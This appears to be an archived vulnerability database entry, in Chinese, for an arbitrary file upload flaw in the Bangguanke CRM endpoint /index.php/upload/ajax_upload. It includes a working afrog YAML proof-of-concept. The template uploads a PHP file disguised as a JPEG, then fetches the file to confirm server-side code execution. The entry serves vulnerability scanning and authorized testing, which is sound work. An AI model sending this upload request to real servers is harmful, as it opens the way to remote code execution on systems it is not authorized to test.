---
title: 'bangguanke-crm-ajax-upload-fileupload: 帮管客CRM客户管理系统-/index.php/upload/ajax_upload接口存在任意文件上传漏洞'
cve: ''
severity: 高危
type: ''
vendor: ''
product: bangguanke-crm-ajax-upload-fileupload
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/bangguanke-crm-ajax-upload-fileupload.yaml
biupoc_url: https://poc.biu.life/ti/CIKJ-fwVosooY2zG8DCGpl9oM6MjDSzkV7EamXW3Oebvx97a4RSjiBECeuKeXYNQr6UP5Kbwmnm7BbuYj_K-aN0naZ_RYcmWx8ZltY16JxGMyW3Ach03bfCpGswVCHR7uDuhh_6-KuAJK1P_5R_DH79OcGO4UQn5L_Pl5hkAbUQ8_8frI5IPwddapRnD6ge3w5Y8zA
references:
- https://cn-sec.com/archives/2445583.html
- https://cloud.tencent.com/developer/article/2098553
- https://blog.csdn.net/jijisaq/article/details/136608675
- https://cn-sec.com/archives/1177105.html
---

# bangguanke-crm-ajax-upload-fileupload: 帮管客CRM客户管理系统-/index.php/upload/ajax_upload接口存在任意文件上传漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/CIKJ-fwVosooY2zG8DCGpl9oM6MjDSzkV7EamXW3Oebvx97a4RSjiBECeuKeXYNQr6UP5Kbwmnm7BbuYj_K-aN0naZ_RYcmWx8ZltY16JxGMyW3Ach03bfCpGswVCHR7uDuhh_6-KuAJK1P_5R_DH79OcGO4UQn5L_Pl5hkAbUQ8_8frI5IPwddapRnD6ge3w5Y8zA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：bangguanke-crm-ajax-upload-fileupload
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

帮管客CRM客户管理系统-/index.php/upload/ajax_upload接口存在任意文件上传漏洞

## PoC

```yaml
id: bangguanke-crm-ajax-upload-fileupload

info:
  name: 帮管客CRM客户管理系统-/index.php/upload/ajax_upload接口存在任意文件上传漏洞
  author: water
  severity: critical
  verified: true
  description: |-
    帮管客CRM客户管理系统-/index.php/upload/ajax_upload接口存在任意文件上传漏洞
  tags: bangguanke,fileupload
  created: 2025/06/16

set:
  rboundary: randomLowercase(8)
  randname: randomLowercase(6)
rules:
  r0:
    request:
      method: POST
      path: /index.php/upload/ajax_upload
      headers:
        Content-Type: multipart/form-data; boundary=----WebKitFormBoundary{{rboundary}}
      body: "------WebKitFormBoundary{{rboundary}}\r\nContent-Disposition: form-data; name=\"file\"; filename=\"{{randname}}.php\"\r\nContent-Type: image/jpeg\r\n\r\n<?php phpinfo();unlink(__FILE__);\r\n------WebKitFormBoundary{{rboundary}}--\r\n"
    expression: |
      response.status == 302 &&
      response.body.bcontains(b'\\u4e0a\\u4f20\\u6210\\u529f')
    output:
      search: '"\"url\":\"(?P<dir>.+?)\"".bsubmatch(response.body)'
      dir: replaceAll(search["dir"],"\\","")

  r1:
    request:
      method: GET
      path: "{{dir}}"
    expression: response.status == 200 && response.body.bcontains(b'PHP Extension') && response.body.bcontains(b'PHP Version')
expression: r0() && r1()
```

独立文件：[`pocs/2025/2025_bangguanke-crm-ajax-upload-fileupload-帮管客crm客户管理系统-index-php-upload-ajax-upload接口存在任意文件上传漏.yaml`](../../pocs/2025/2025_bangguanke-crm-ajax-upload-fileupload-帮管客crm客户管理系统-index-php-upload-ajax-upload接口存在任意文件上传漏.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/bangguanke-crm-ajax-upload-fileupload.yaml
- https://cn-sec.com/archives/2445583.html
- https://cloud.tencent.com/developer/article/2098553
- https://blog.csdn.net/jijisaq/article/details/136608675
- https://cn-sec.com/archives/1177105.html
